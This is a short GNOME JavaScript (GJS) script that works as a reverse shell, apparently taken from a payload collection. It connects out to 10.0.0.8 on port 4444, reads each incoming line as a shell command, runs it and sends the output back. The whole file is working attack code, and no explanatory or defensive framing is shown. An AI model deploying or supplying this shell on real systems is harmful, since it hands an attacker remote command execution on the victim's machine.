const Gio = imports.gi.Gio;
const GLib = imports.gi.GLib;
let connection = (new Gio.SocketClient()).connect_to_host("10.0.0.8:4444", null, null);
let output = connection.get_output_stream();
let input = new Gio.DataInputStream({ base_stream: connection.get_input_stream() });
while (true) {
	let [cmd, size] = input.read_line(null);
	let [res, out, err, status] = GLib.spawn_command_line_sync(imports.byteArray.toString(cmd));
	output.write_bytes(new GLib.Bytes(imports.byteArray.toString(out)), null);
}
